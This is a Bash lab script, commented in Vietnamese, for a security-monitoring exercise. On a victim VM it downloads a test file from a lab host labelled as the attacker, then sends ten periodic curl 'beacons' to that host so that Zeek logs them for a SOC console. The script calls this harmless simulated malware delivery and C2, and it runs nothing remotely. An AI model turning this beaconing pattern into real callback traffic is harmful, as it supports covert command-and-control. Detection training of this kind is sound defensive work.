#!/bin/bash
# =====================================================================
#  UC07 - DEMO Malware delivery & C2 (mo phong) - PHAN TREN VIC (Ubuntu22 10.10.10.20)
#  Tai file test qua HTTP + mo phong beacon dinh ky (VO HAI, khong thuc thi lenh tu xa).
#  TIEN QUYET: tren Kali da chay atk_prepare_and_serve.sh (dang phuc vu 10.10.10.10:8000).
#  Chay:  bash vic_download_and_beacon.sh
#  Dung beacon: Ctrl+C (script chay toi da 5 phut roi tu dung, tranh treo mai).
# =====================================================================
set -u
ATK=10.10.10.10:8000
CYN='\e[1;36m'; YEL='\e[1;33m'; GRN='\e[1;32m'; NC='\e[0m'
say(){ echo -e "\n${CYN}==> $*${NC}"; }

clear
echo -e "${YEL}=====================================================${NC}"
echo -e "${YEL}  UC07 - DEMO FILE DOWNLOAD + BEACON MO PHONG (VO HAI)${NC}"
echo -e "${YEL}  VIC 10.10.10.20  -->  ATK ${ATK}${NC}"
echo -e "${YEL}=====================================================${NC}"
sleep 2

say "Buoc 1/2 - Tai file test (di qua link bi sniff -> Zeek ghi files.log)"
echo -e "${YEL}curl -O http://${ATK}/testfile.bin${NC}"
curl -O "http://${ATK}/testfile.bin"
sha256sum testfile.bin
echo "So sanh hash nay voi hash goc ghi o Buoc 1 tren ATK (testfile.sha256)."
sleep 2

say "Buoc 2/2 - Mo phong beacon: ket noi dinh ky 30s toi ATK, toi da 5 phut (10 lan) roi tu dung"
echo -e "${YEL}for i in \$(seq 1 10); do curl -s http://${ATK}/beacon >/dev/null; sleep 30; done${NC}"
for i in $(seq 1 10); do
  echo "beacon #$i -> http://${ATK}/beacon  ($(date +%T))"
  curl -s "http://${ATK}/beacon" >/dev/null
  sleep 30
done

say "XONG phan beacon (10 lan, tu dung)."
echo -e "${GRN}Gio mo SOC Console https://10.10.1.2 de xem files.log + mau beacon deu trong conn.log.${NC}"
